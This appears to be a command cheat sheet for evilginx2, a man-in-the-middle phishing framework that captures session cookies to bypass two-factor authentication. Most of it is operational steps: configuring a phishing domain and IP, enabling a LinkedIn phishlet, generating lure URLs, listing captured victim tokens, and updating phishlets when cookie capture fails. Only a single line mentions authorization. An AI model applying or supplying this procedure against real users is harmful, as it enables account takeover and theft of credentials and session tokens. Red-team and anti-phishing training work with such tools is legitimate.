# Introduction

+ evilginx2 is a man-in-the-middle phishing framework that not only shows a clone of a real login page but also captures session cookies (auth tokens), bypassing 2FA.
+ It proxies genuine traffic to the real site while sitting in between — the victim logs in for real, and evilginx2 silently records the set-cookie headers.
+ Phishing pages are defined by *phishlets* — YAML configs mapping subdomains, proxy URLs, and auth-cookie rules.
+ Include its `evilginx2` tool on modern Kali (successor: `evilginx3` / GoPhish-style setups exist too).

# Commands

1. **Launch evilginx2 with your phishlets directory:**
```bash
$ evilginx2 -p ./phishlets
```
+ Runs an interactive console (Lua-like REPL) once the binary starts.

2. **Set your phishing domain and external IP in the console:**
```bash
$ config domain phishserv.example.com
$ config ip 203.0.113.7
```
+ DNS A/NS records for that domain must point to your attacking box.

3. **Load/enable a phishlet:**
```bash
$ phishlets hostname linkedin l.phishserv.example.com
$ phishlets enable linkedin
```
+ First run fetches TLS certs automatically via Let's Encrypt.

4. **Create a lure (shortened phishing URL) and get it:**
```bash
$ lures create linkedin
$ lures get-url 0
```
+ The returned link is what you embed in your lure email/message.

5. **See captured sessions / tokens:**
```bash
$ session list
```
+ Each session shows the victim's IP, UA, captured cookies and auth tokens.

## Options

+ `-p <dir>` — set the phishlet directory (default `./phishlets`).
+ Phishlet YAML keys: `proxy_handles`, `auth_tokens`, `login_urls`, `subfilters`.
+ `lures create <phishlet>` builds an IDs-based redirect lure; `lures get-url <id>` returns the usable phishing link.

## Notes

+ Only run against targets you're authorized to phish (internal red team, training) — login credential capture is criminal otherwise.
+ Requires control of DNS for a domain and open ports 80/443 for cert issuance and proxying.
+ Target sites change their cookie names frequently — update the phishlet's `auth_tokens` block when a session capture starts failing.
+ Kali: `apt install evilginx2`.
+ Arch: not packaged — `git clone https://github.com/kgretzky/evilginx2`, install Go 1.20+, then `make` and run `./bin/evilginx2`.
